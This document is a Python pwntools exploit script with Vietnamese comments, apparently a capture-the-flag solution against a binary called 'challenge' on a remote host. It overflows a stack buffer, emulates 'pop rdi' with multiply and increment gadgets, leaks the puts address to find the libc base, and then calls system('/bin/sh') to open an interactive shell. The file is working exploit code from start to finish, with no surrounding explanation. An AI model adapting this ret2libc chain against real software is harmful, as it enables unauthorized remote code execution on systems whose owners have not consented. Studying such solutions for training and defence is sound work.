from pwn import *

# context.log_level = 'debug'

# Khởi tạo
exe = ELF('./challenge')
libc = ELF('./libc.so.6')

# p = process(['./challenge'], env={"LD_PRELOAD": "./libc.so.6"})
p = remote('10.42.77.10', 1337)

# Các gadget toán học từ rejected_instructions
pop_rax = 0x40114a
imul_rdi_rax = 0x401150
inc_rdi = 0x40114c
ret_gadget = 0x40114b

# Hàm tạo ROP chain giả lập 'pop rdi'
def set_rdi(target_val):
    chain = b''
    chain += p64(pop_rax)
    chain += p64(0)
    chain += p64(imul_rdi_rax) # RDI = RDI * 0 = 0
    chain += p64(inc_rdi)      # RDI = 0 + 1 = 1
    chain += p64(pop_rax)
    chain += p64(target_val)
    chain += p64(imul_rdi_rax) # RDI = 1 * target_val = target_val
    return chain

offset = 40
padding = b'A' * offset

log.info("PHASE 1: LEAK LIBC ADDRESS")
payload1 = padding
payload1 += set_rdi(exe.got['puts'])    # Set RDI = puts@GOT
payload1 += p64(exe.plt['puts'])        # Gọi puts()
payload1 += p64(exe.symbols['main'])    # Quay xe về main

p.sendafter(b"ENTER STRING:\n", payload1)
p.recvline()

# Xử lý địa chỉ leak
leaked_puts_raw = p.recvline().strip()
if len(leaked_puts_raw) < 6:
    log.error("Rerun script!")
    exit()

leaked_puts = u64(leaked_puts_raw.ljust(8, b'\x00'))
log.success(f"Leaked puts@GLIBC: {hex(leaked_puts)}")

# Tính toán Libc Base
libc.address = leaked_puts - libc.symbols['puts']
log.success(f"Libc base: {hex(libc.address)}")

system_addr = libc.symbols['system']
binsh_addr = next(libc.search(b'/bin/sh'))

log.info("PHASE 2: SPAWN SHELL")
payload2 = padding
payload2 += set_rdi(binsh_addr)         # Set RDI = "/bin/sh"
payload2 += p64(ret_gadget)             # Stack Alignment (Rất quan trọng trên 64-bit)
payload2 += p64(system_addr)            # Gọi system()

p.sendafter(b"ENTER STRING:\n", payload2)

p.interactive()